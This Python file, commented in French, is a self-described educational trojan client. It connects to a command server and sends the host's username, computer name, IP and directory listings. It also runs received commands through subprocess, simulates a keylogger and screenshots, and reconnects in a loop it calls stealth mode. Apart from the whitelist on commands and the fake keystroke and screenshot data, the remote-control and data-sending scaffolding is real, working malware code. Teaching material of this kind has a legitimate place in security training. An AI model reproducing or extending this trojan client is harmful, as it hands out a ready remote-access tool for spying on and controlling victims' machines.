#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
TROJAN EDUCATIF - CLIENT (client.exe)
=====================================
ATTENTION: CECI EST UN OUTIL EDUCATIF UNIQUEMENT!
Ce programme simule un client trojan à des fins d'enseignement.
NE PAS UTILISER À DES FINS MALVEILLANTES!

Auteur: Démonstration éducative
Objectif: Comprendre le fonctionnement des trojans
"""

import socket
import json
import time
import os
import platform
import threading
import base64
import subprocess
import sys
from datetime import datetime

class TrojanClient:
    def __init__(self, server_host='127.0.0.1', server_port=4444):
        self.server_host = server_host
        self.server_port = server_port
        self.socket = None
        self.connected = False
        self.keylogger_active = False
        
    def connect_to_server(self):
        """Tente de se connecter au serveur"""
        max_retries = 5
        retry_count = 0
        
        while retry_count < max_retries and not self.connected:
            try:
                self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.socket.connect((self.server_host, self.server_port))
                self.connected = True
                
                print(f"✅ [DEMO] Connecté au serveur {self.server_host}:{self.server_port}")
                
                # Envoyer les informations système
                self.send_system_info()
                
                # Démarrer l'écoute des commandes
                self.listen_for_commands()
                
            except socket.error as e:
                retry_count += 1
                print(f"❌ [DEMO] Tentative {retry_count}/{max_retries} échouée: {e}")
                if retry_count < max_retries:
                    time.sleep(5)  # Attendre 5 secondes avant de réessayer
                    
        if not self.connected:
            print("❌ [DEMO] Impossible de se connecter au serveur")
            
    def send_system_info(self):
        """Envoie les informations système au serveur"""
        try:
            system_info = {
                'type': 'system_info',
                'os': f"{platform.system()} {platform.release()}",
                'user': os.getenv('USERNAME', 'Inconnu'),
                'computer': platform.node(),
                'ip': self.get_local_ip(),
                'python_version': platform.python_version(),
                'timestamp': datetime.now().isoformat()
            }
            
            self.send_message(system_info)
            print("📊 [DEMO] Informations système envoyées")
            
        except Exception as e:
            print(f"❌ [DEMO] Erreur envoi info système: {e}")
            
    def get_local_ip(self):
        """Obtient l'adresse IP locale"""
        try:
            # Créer une connexion temporaire pour obtenir l'IP
            temp_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            temp_socket.connect(("8.8.8.8", 80))
            local_ip = temp_socket.getsockname()[0]
            temp_socket.close()
            return local_ip
        except:
            return "Inconnue"
            
    def send_message(self, message):
        """Envoie un message au serveur"""
        try:
            if self.connected and self.socket:
                data = json.dumps(message)
                self.socket.send(data.encode('utf-8'))
        except Exception as e:
            print(f"❌ [DEMO] Erreur envoi message: {e}")
            self.connected = False
            
    def listen_for_commands(self):
        """Écoute les commandes du serveur"""
        try:
            while self.connected:
                data = self.socket.recv(4096).decode('utf-8')
                if not data:
                    break
                    
                try:
                    command_data = json.loads(data)
                    self.process_command(command_data)
                except json.JSONDecodeError as e:
                    print(f"❌ [DEMO] Commande invalide reçue: {e}")
                    
        except Exception as e:
            print(f"❌ [DEMO] Erreur écoute commandes: {e}")
        finally:
            self.disconnect()
            
    def process_command(self, command_data):
        """Traite une commande reçue du serveur"""
        command = command_data.get('command', '')
        
        print(f"📨 [DEMO] Commande reçue: {command}")
        
        if command == 'screenshot':
            self.take_screenshot()
        elif command == 'start_keylog':
            self.start_keylogger()
        elif command == 'stop_keylog':
            self.stop_keylogger()
        elif command == 'list_files':
            self.list_files()
        elif command.startswith('execute:'):
            cmd_to_execute = command[8:]  # Retirer "execute:"
            self.execute_command(cmd_to_execute)
        elif command == 'heartbeat':
            self.send_heartbeat()
        else:
            print(f"⚠️  [DEMO] Commande inconnue: {command}")
            
    def take_screenshot(self):
        """Prend une capture d'écran (simulation)"""
        try:
            # Dans un vrai trojan, ceci utiliserait PIL ou des API système
            # Ici, on simule juste l'action
            print("📸 [DEMO] Simulation capture d'écran...")
            
            # Simulation d'une capture (données factices)
            fake_screenshot = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8/5+hHgAHggJ/PchI7wAAAABJRU5ErkJggg=="
            
            message = {
                'type': 'screenshot',
                'data': fake_screenshot,
                'timestamp': datetime.now().isoformat()
            }
            
            self.send_message(message)
            print("📸 [DEMO] Capture d'écran simulée envoyée")
            
        except Exception as e:
            print(f"❌ [DEMO] Erreur capture d'écran: {e}")
            
    def start_keylogger(self):
        """Démarre le keylogger (simulation)"""
        if not self.keylogger_active:
            self.keylogger_active = True
            print("⌨️  [DEMO] Simulation keylogger démarré")
            
            # Démarrer le thread de simulation keylogger
            keylog_thread = threading.Thread(target=self.simulate_keylogger)
            keylog_thread.daemon = True
            keylog_thread.start()
        else:
            print("⚠️  [DEMO] Keylogger déjà actif")
            
    def simulate_keylogger(self):
        """Simule l'enregistrement de frappes clavier"""
        simulation_keys = [
            "Utilisateur tape: 'password123'",
            "Utilisateur tape: 'email@example.com'",
            "Utilisateur tape: 'Document secret.txt'",
            "Touche spéciale: [CTRL+C]",
            "Utilisateur tape: 'nouveau_mot_de_passe'"
        ]
        
        index = 0
        while self.keylogger_active and self.connected:
            time.sleep(10)  # Attendre 10 secondes entre les simulations
            
            if index < len(simulation_keys):
                message = {
                    'type': 'keylog',
                    'keys': simulation_keys[index],
                    'timestamp': datetime.now().isoformat()
                }
                
                self.send_message(message)
                print(f"⌨️  [DEMO] Simulation frappe: {simulation_keys[index]}")
                index += 1
            else:
                index = 0  # Recommencer la simulation
                
    def stop_keylogger(self):
        """Arrête le keylogger"""
        self.keylogger_active = False
        print("⌨️  [DEMO] Keylogger arrêté")
        
    def list_files(self):
        """Liste les fichiers du répertoire courant"""
        try:
            files = []
            current_dir = os.getcwd()
            
            for item in os.listdir(current_dir):
                if os.path.isfile(item):
                    size = os.path.getsize(item)
                    files.append({
                        'name': item,
                        'size': size,
                        'type': 'file'
                    })
                else:
                    files.append({
                        'name': item,
                        'type': 'directory'
                    })
                    
            message = {
                'type': 'file_list',
                'path': current_dir,
                'files': files,
                'timestamp': datetime.now().isoformat()
            }
            
            self.send_message(message)
            print(f"📁 [DEMO] Liste de {len(files)} fichiers envoyée")
            
        except Exception as e:
            print(f"❌ [DEMO] Erreur listage fichiers: {e}")
            
    def execute_command(self, command):
        """Exécute une commande système (avec restrictions pour la sécurité)"""
        try:
            # ATTENTION: Dans un vrai trojan, ceci serait dangereux
            # Ici, on limite aux commandes inoffensives pour la démo
            safe_commands = ['dir', 'ls', 'whoami', 'hostname', 'date', 'time']
            
            if command.lower() in safe_commands:
                result = subprocess.run(command, shell=True, capture_output=True, text=True)
                output = result.stdout + result.stderr
                
                message = {
                    'type': 'command_result',
                    'command': command,
                    'output': output[:1000],  # Limiter à 1000 caractères
                    'timestamp': datetime.now().isoformat()
                }
                
                self.send_message(message)
                print(f"💻 [DEMO] Commande '{command}' exécutée")
            else:
                print(f"⛔ [DEMO] Commande '{command}' refusée pour des raisons de sécurité")
                
        except Exception as e:
            print(f"❌ [DEMO] Erreur exécution commande: {e}")
            
    def send_heartbeat(self):
        """Envoie un signal de vie au serveur"""
        message = {
            'type': 'heartbeat',
            'timestamp': datetime.now().isoformat()
        }
        self.send_message(message)
        
    def disconnect(self):
        """Se déconnecte du serveur"""
        self.connected = False
        self.keylogger_active = False
        
        if self.socket:
            try:
                self.socket.close()
            except:
                pass
                
        print("🔌 [DEMO] Déconnecté du serveur")
        
    def run_stealth_mode(self):
        """Mode furtif (simulation)"""
        print("👻 [DEMO] Mode furtif activé - En attente de reconnexion...")
        
        while True:
            if not self.connected:
                self.connect_to_server()
                
            # Attendre avant la prochaine tentative
            time.sleep(30)

def main():
    """Fonction principale"""
    print("=" * 50)
    print("🎯 TROJAN EDUCATIF - CLIENT")
    print("=" * 50)
    print("⚠️  AVERTISSEMENT: OUTIL EDUCATIF UNIQUEMENT!")
    print("📚 Objectif: Formation en cybersécurité")
    print("🔒 Usage: Comprendre les techniques des malwares")
    print("❌ NE PAS UTILISER À DES FINS MALVEILLANTES!")
    print("=" * 50)
    
    # Créer le client
    client = TrojanClient()
    
    try:
        # Démarrer en mode furtif
        client.run_stealth_mode()
    except KeyboardInterrupt:
        print("\n🛑 [DEMO] Arrêt du client...")
        client.disconnect()

if __name__ == "__main__":
    main()